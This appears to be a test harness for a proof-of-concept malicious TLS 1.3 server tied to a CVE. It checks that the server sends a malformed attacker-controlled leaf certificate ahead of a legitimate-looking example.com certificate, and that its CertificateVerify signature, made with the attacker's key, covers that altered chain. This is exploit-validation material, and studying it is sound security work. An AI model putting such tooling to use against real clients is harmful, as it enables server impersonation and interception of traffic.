#include "../src/CVE114015TLSServerCore.mm"

#include <objc/runtime.h>

#include <openssl/bio.h>
#include <openssl/err.h>
#include <openssl/evp.h>
#include <openssl/rsa.h>
#include <openssl/ssl.h>
#include <openssl/x509v3.h>

#include <stdio.h>
#include <string.h>
#include <string>
#include <vector>

struct CVE114015Trace {
    std::vector<unsigned char> transcript;
    std::vector<std::vector<unsigned char>> certificates;
    std::vector<unsigned char> certificateVerify;
    std::vector<unsigned char> messageTypes;
    bool sawCertificateVerify = false;
};

static bool TestReadU24(const unsigned char *data, size_t size,
    size_t &position, size_t &value)
{
    if (position + 3 > size)
        return false;
    value = (static_cast<size_t>(data[position]) << 16)
        | (static_cast<size_t>(data[position + 1]) << 8)
        | data[position + 2];
    position += 3;
    return true;
}

static bool TestHandshakePayload(const void *buffer, size_t length,
    const unsigned char **payload, size_t &payloadLength)
{
    const unsigned char *bytes =
        static_cast<const unsigned char *>(buffer);
    if (length < 4)
        return false;
    const size_t declared = (static_cast<size_t>(bytes[1]) << 16)
        | (static_cast<size_t>(bytes[2]) << 8) | bytes[3];
    if (declared == length - 4) {
        *payload = bytes + 4;
        payloadLength = length - 4;
        return true;
    }
    *payload = bytes;
    payloadLength = length;
    return true;
}

static void TestMessageCallback(int writeSide, __unused int version,
    int contentType, const void *buffer, size_t length, __unused SSL *ssl,
    void *argument)
{
    if (contentType != SSL3_RT_HANDSHAKE || length < 4)
        return;
    CVE114015Trace *trace = static_cast<CVE114015Trace *>(argument);
    const unsigned char *raw =
        static_cast<const unsigned char *>(buffer);
    const unsigned char messageType = raw[0];
    const unsigned char *payload = nullptr;
    size_t payloadLength = 0;
    if (!TestHandshakePayload(buffer, length, &payload, payloadLength))
        return;

    if (messageType == SSL3_MT_CERTIFICATE_VERIFY) {
        trace->certificateVerify.assign(payload, payload + payloadLength);
        trace->sawCertificateVerify = true;
        return;
    }
    if (trace->sawCertificateVerify)
        return;

    const unsigned char *stored = raw;
    std::vector<unsigned char> reconstructed;
    const size_t declared = (static_cast<size_t>(raw[1]) << 16)
        | (static_cast<size_t>(raw[2]) << 8) | raw[3];
    if (declared != length - 4) {
        reconstructed.reserve(length + 4);
        reconstructed.push_back(messageType);
        reconstructed.push_back(
            static_cast<unsigned char>((payloadLength >> 16) & 0xffU));
        reconstructed.push_back(
            static_cast<unsigned char>((payloadLength >> 8) & 0xffU));
        reconstructed.push_back(
            static_cast<unsigned char>(payloadLength & 0xffU));
        reconstructed.insert(reconstructed.end(), payload,
            payload + payloadLength);
        stored = reconstructed.data();
        length = reconstructed.size();
    }
    trace->transcript.insert(trace->transcript.end(), stored, stored + length);
    trace->messageTypes.push_back(messageType);

    if (messageType != SSL3_MT_CERTIFICATE)
        return;
    size_t cursor = 0;
    if (payloadLength == 0)
        return;
    const size_t contextLength = payload[cursor++];
    if (cursor + contextLength > payloadLength)
        return;
    cursor += contextLength;
    size_t listLength = 0;
    if (!TestReadU24(payload, payloadLength, cursor, listLength)
        || cursor + listLength != payloadLength)
        return;
    while (cursor < payloadLength) {
        size_t certificateLength = 0;
        if (!TestReadU24(payload, payloadLength, cursor, certificateLength)
            || cursor + certificateLength > payloadLength)
            return;
        trace->certificates.emplace_back(payload + cursor,
            payload + cursor + certificateLength);
        cursor += certificateLength;
        if (cursor + 2 > payloadLength)
            return;
        const size_t extensionsLength =
            (static_cast<size_t>(payload[cursor]) << 8)
            | payload[cursor + 1];
        cursor += 2;
        if (cursor + extensionsLength > payloadLength)
            return;
        cursor += extensionsLength;
    }
}

static X509 *TestCreateExampleCertificate()
{
    EVP_PKEY_CTX *keyContext = EVP_PKEY_CTX_new_id(EVP_PKEY_RSA, nullptr);
    EVP_PKEY *key = nullptr;
    EVP_PKEY_keygen_init(keyContext);
    EVP_PKEY_CTX_set_rsa_keygen_bits(keyContext, 2048);
    EVP_PKEY_keygen(keyContext, &key);
    EVP_PKEY_CTX_free(keyContext);
    X509 *certificate = X509_new_ex(nullptr, nullptr);
    X509_set_version(certificate, 2);
    ASN1_INTEGER_set(X509_get_serialNumber(certificate), 9);
    X509_gmtime_adj(X509_getm_notBefore(certificate), -3600);
    X509_gmtime_adj(X509_getm_notAfter(certificate), 86400);
    X509_NAME *name = X509_get_subject_name(certificate);
    X509_NAME_add_entry_by_txt(name, "CN", MBSTRING_ASC,
        reinterpret_cast<const unsigned char *>("example.com"), -1, -1, 0);
    X509_set_issuer_name(certificate, name);
    X509_set_pubkey(certificate, key);
    X509V3_CTX extensionContext;
    X509V3_set_ctx_nodb(&extensionContext);
    X509V3_set_ctx(&extensionContext, certificate, certificate, nullptr,
        nullptr, 0);
    X509_EXTENSION *san = X509V3_EXT_conf_nid(nullptr, &extensionContext,
        NID_subject_alt_name, "DNS:example.com");
    X509_add_ext(certificate, san, -1);
    X509_EXTENSION_free(san);
    X509_sign(certificate, key, EVP_sha256());
    EVP_PKEY_free(key);
    return certificate;
}

static NSData *TestSerializeCertificate(X509 *certificate)
{
    unsigned char *buffer = nullptr;
    int length = i2d_X509(certificate, &buffer);
    NSData *data = [NSData dataWithBytes:buffer length:length];
    OPENSSL_free(buffer);
    return data;
}

static const EVP_MD *TestTranscriptDigest(const CVE114015Trace &trace)
{
    if (trace.transcript.size() < 8
        || trace.transcript[0] != SSL3_MT_CLIENT_HELLO)
        return nullptr;
    const size_t clientHelloLength =
        (static_cast<size_t>(trace.transcript[1]) << 16)
        | (static_cast<size_t>(trace.transcript[2]) << 8)
        | trace.transcript[3];
    const size_t serverHello = 4 + clientHelloLength;
    if (serverHello + 39 > trace.transcript.size()
        || trace.transcript[serverHello] != SSL3_MT_SERVER_HELLO)
        return nullptr;
    const unsigned char *hello = trace.transcript.data() + serverHello + 4;
    const size_t sessionIDLength = hello[34];
    const size_t cipherOffset = 35 + sessionIDLength;
    if (serverHello + 4 + cipherOffset + 2 > trace.transcript.size())
        return nullptr;
    const unsigned int cipher =
        (static_cast<unsigned int>(hello[cipherOffset]) << 8)
        | hello[cipherOffset + 1];
    switch (cipher) {
    case 0x1301:
    case 0x1303:
        return EVP_sha256();
    case 0x1302:
        return EVP_sha384();
    default:
        return nullptr;
    }
}

static bool TestVerifyCertificateVerify(const CVE114015Trace &trace,
    X509 *dummyCertificate)
{
    if (trace.certificateVerify.size() < 4
        || trace.transcript.empty())
        return false;
    const unsigned char *signatureData = trace.certificateVerify.data();
    const unsigned int algorithm =
        (static_cast<unsigned int>(signatureData[0]) << 8)
        | signatureData[1];
    const size_t signatureLength =
        (static_cast<size_t>(signatureData[2]) << 8) | signatureData[3];
    if (signatureLength + 4 != trace.certificateVerify.size())
        return false;

    const EVP_MD *signatureDigest = nullptr;
    switch (algorithm) {
    case 0x0804:
    case 0x0809:
        signatureDigest = EVP_sha256();
        break;
    case 0x0805:
    case 0x080a:
        signatureDigest = EVP_sha384();
        break;
    case 0x0806:
    case 0x080b:
        signatureDigest = EVP_sha512();
        break;
    default:
        return false;
    }
    const EVP_MD *transcriptDigest = TestTranscriptDigest(trace);
    if (transcriptDigest == nullptr)
        return false;

    unsigned char transcriptHash[EVP_MAX_MD_SIZE];
    unsigned int transcriptHashLength = 0;
    if (EVP_Digest(trace.transcript.data(), trace.transcript.size(),
            transcriptHash, &transcriptHashLength, transcriptDigest,
            nullptr) != 1)
        return false;

    unsigned char signedContent[64 + 64 + 1 + EVP_MAX_MD_SIZE];
    memset(signedContent, 0x20, 64);
    const char *label = "TLS 1.3, server CertificateVerify";
    const size_t labelLength = strlen(label);
    memcpy(signedContent + 64, label, labelLength);
    signedContent[64 + labelLength] = 0;
    memcpy(signedContent + 65 + labelLength, transcriptHash,
        transcriptHashLength);
    const size_t signedContentLength =
        65 + labelLength + transcriptHashLength;

    EVP_MD_CTX *context = EVP_MD_CTX_new();
    EVP_PKEY_CTX *keyContext = nullptr;
    EVP_PKEY *publicKey = X509_get0_pubkey(dummyCertificate);
    bool valid = context != nullptr && publicKey != nullptr
        && EVP_DigestVerifyInit(context, &keyContext, signatureDigest,
               nullptr,
               publicKey) == 1
        && EVP_PKEY_CTX_set_rsa_padding(keyContext,
               RSA_PKCS1_PSS_PADDING) == 1
        && EVP_PKEY_CTX_set_rsa_pss_saltlen(keyContext,
               EVP_MD_get_size(signatureDigest)) == 1
        && EVP_PKEY_CTX_set_rsa_mgf1_md(keyContext,
               signatureDigest) == 1
        && EVP_DigestVerifyUpdate(context, signedContent,
               signedContentLength) == 1
        ;
    int verifyResult = -99;
    if (valid) {
        verifyResult = EVP_DigestVerifyFinal(context, signatureData + 4,
            signatureLength);
        valid = verifyResult == 1;
    }
    if (!valid) {
        unsigned long error = ERR_peek_last_error();
        fprintf(stderr,
            "verify detail alg=%04x transcript=%zu messages=%zu result=%d err=%s\n",
            algorithm, trace.transcript.size(), trace.messageTypes.size(),
            verifyResult, error != 0 ? ERR_reason_error_string(error)
                                     : "none");
        fprintf(stderr, "message types:");
        for (unsigned char type : trace.messageTypes)
            fprintf(stderr, " %u", type);
        fprintf(stderr, "\n");
        fprintf(stderr, "test transcript hash:");
        for (unsigned int index = 0; index < transcriptHashLength; index++)
            fprintf(stderr, "%02x", transcriptHash[index]);
        fprintf(stderr, "\n");
    }
    EVP_MD_CTX_free(context);
    return valid;
}

int main()
{
    @autoreleasepool {
        X509 *example = TestCreateExampleCertificate();
        NSData *exampleDER = TestSerializeCertificate(example);
        X509_free(example);

        CVE114015TLSServerCore *server =
            [[CVE114015TLSServerCore alloc]
                initWithServerName:@"example.com"
                enableH2:NO
                realChain:@[exampleDER]];
        if (server == nil) {
            fprintf(stderr, "failed to create TLS 1.3 test server\n");
            return 1;
        }
        SSL *serverSSL = nullptr;
        Ivar serverSSLIVar =
            class_getInstanceVariable(server.class, "_ssl");
        serverSSL = *(SSL **)((char *)(__bridge void *)server
            + ivar_getOffset(serverSSLIVar));
        CVE114015Trace trace;
        SSL_set_msg_callback(serverSSL, TestMessageCallback);
        SSL_set_msg_callback_arg(serverSSL, &trace);

        SSL_CTX *clientContext = SSL_CTX_new(TLS_client_method());
        SSL_CTX_set_min_proto_version(clientContext, TLS1_3_VERSION);
        SSL_CTX_set_max_proto_version(clientContext, TLS1_3_VERSION);
        SSL_CTX_set_verify(clientContext, SSL_VERIFY_NONE, nullptr);
        SSL *client = SSL_new(clientContext);
        SSL_CTX_free(clientContext);
        BIO *clientRead = BIO_new(BIO_s_mem());
        BIO *clientWrite = BIO_new(BIO_s_mem());
        SSL_set_bio(client, clientRead, clientWrite);
        SSL_set_tlsext_host_name(client, "example.com");
        SSL_set_connect_state(client);

        ERR_clear_error();
        SSL_connect(client);
        const size_t pending = BIO_ctrl_pending(clientWrite);
        std::vector<unsigned char> clientHello(pending);
        size_t readBytes = 0;
        BIO_read_ex(clientWrite, clientHello.data(), pending, &readBytes);
        [server receiveCiphertext:
            [NSData dataWithBytes:clientHello.data() length:readBytes]];
        [server handshake];
        NSData *flight = [server takeCiphertext];
        if (flight.length == 0 || trace.certificates.empty()
            || !trace.sawCertificateVerify) {
            fprintf(stderr,
                "TLS 1.3 flight incomplete: output=%zu certs=%zu cv=%d\n",
                flight.length, trace.certificates.size(),
                trace.sawCertificateVerify);
            return 2;
        }

        CVEAttackerIdentity *identity = CVE114015GetIdentity();
        if (trace.certificates.size() != 2
            || trace.certificates[0] != identity->malformedLeaf
            || trace.certificates[1].size() != exampleDER.length
            || memcmp(trace.certificates[1].data(), exampleDER.bytes,
                   exampleDER.length) != 0) {
            fprintf(stderr, "TLS 1.3 wire chain mismatch\n");
            return 3;
        }
        if (!TestVerifyCertificateVerify(trace,
                identity->dummyCertificate)) {
            fprintf(stderr,
                "TLS 1.3 CertificateVerify did not cover modified chain\n");
            return 4;
        }

        printf("PASS tls13_certs=%zu transcript=%zu cv_signature=valid\n",
            trace.certificates.size(), trace.transcript.size());
        SSL_free(client);
        return 0;
    }
}
